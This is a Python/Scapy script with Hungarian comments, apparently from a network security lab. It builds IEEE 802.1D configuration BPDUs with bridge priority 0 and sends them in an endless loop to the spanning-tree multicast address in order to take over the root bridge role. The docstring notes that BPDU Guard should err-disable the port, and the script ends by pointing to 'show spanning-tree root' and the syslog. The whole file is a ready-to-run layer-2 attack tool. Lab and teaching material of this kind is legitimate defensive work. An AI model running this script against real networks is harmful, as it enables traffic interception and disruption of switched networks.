#!/usr/bin/env python3
r"""0 prioritású BPDU-k küldése — a támadó igyekszik root bridge-gé válni.
A BPDU Guard emiatt err-disabled állapotba teszi a portot.

Futtatás (Linux/macOS): sudo python stp_takeover.py eth0
Futtatás (Windows): emelt PowerShellben
  & .\.venv\Scripts\python.exe attacker\stp_takeover.py "Ethernet"

Megjegyzés: a BPDU 802.3/LLC keret (hosszmezővel, nem EtherType-tal),
ezért a Dot3 + LLC + Raw rétegeket használjuk.
"""
import sys, time
from scapy.all import Dot3, LLC, Raw, sendp, conf

from _common import pick_iface, mac_of, ensure_utf8_stdout, ensure_privileges


def stp_config_bpdu(root_id, bridge_id):
    """IEEE 802.1D Config BPDU — 35 bájt: 5 fejléc + 8 + 4 + 8 + 2 + 8."""
    header = b"\x00\x00"       # protocol identifier
    header += b"\x00"          # protocol version
    header += b"\x00"          # BPDU type = config
    header += b"\x00"          # flags
    path_cost = b"\x00\x00\x00\x00"  # 4 bájt (nem 2!)
    # Message Age = 0 (root által generált BPDU), Max Age = 20, Hello = 4,
    # Forward Delay = 10. A 20-as Message Age-t a hidak elutasíthatják.
    timers = b"\x00\x00\x14\x00\x04\x00\x0a\x00"
    bpdu = header + root_id + path_cost + bridge_id + b"\x80\x01" + timers
    assert len(bpdu) == 35
    return bpdu


def main():
    ensure_utf8_stdout()
    ensure_privileges()
    iface = pick_iface(sys.argv[1] if len(sys.argv) > 1 else None)
    conf.iface = iface
    att_mac = mac_of(iface)
    bid = b"\x00\x00" + bytes.fromhex(att_mac.replace(":", ""))
    # Dot3: 802.3 hosszmező (0x0026), nem EtherType 0x9000 — a Cisco STP
    # 802.3/LLC keretet vár, különben figyelmen kívül hagyhatja a BPDU-t.
    frame = (Dot3(dst="01:80:c2:00:00:00", src=att_mac) /
             LLC(dsap=0x42, ssap=0x42, ctrl=3) /
             Raw(stp_config_bpdu(bid, bid)))
    print("[*] Rogue superior BPDU-k küldése (priority 0)... Ctrl+C a leállításhoz.")
    try:
        while True:
            sendp(frame, verbose=0, iface=iface)
            time.sleep(2)
    except KeyboardInterrupt:
        print("[!] Leállítva. Nézd: 'show spanning-tree root' + syslog.")


if __name__ == "__main__":
    main()
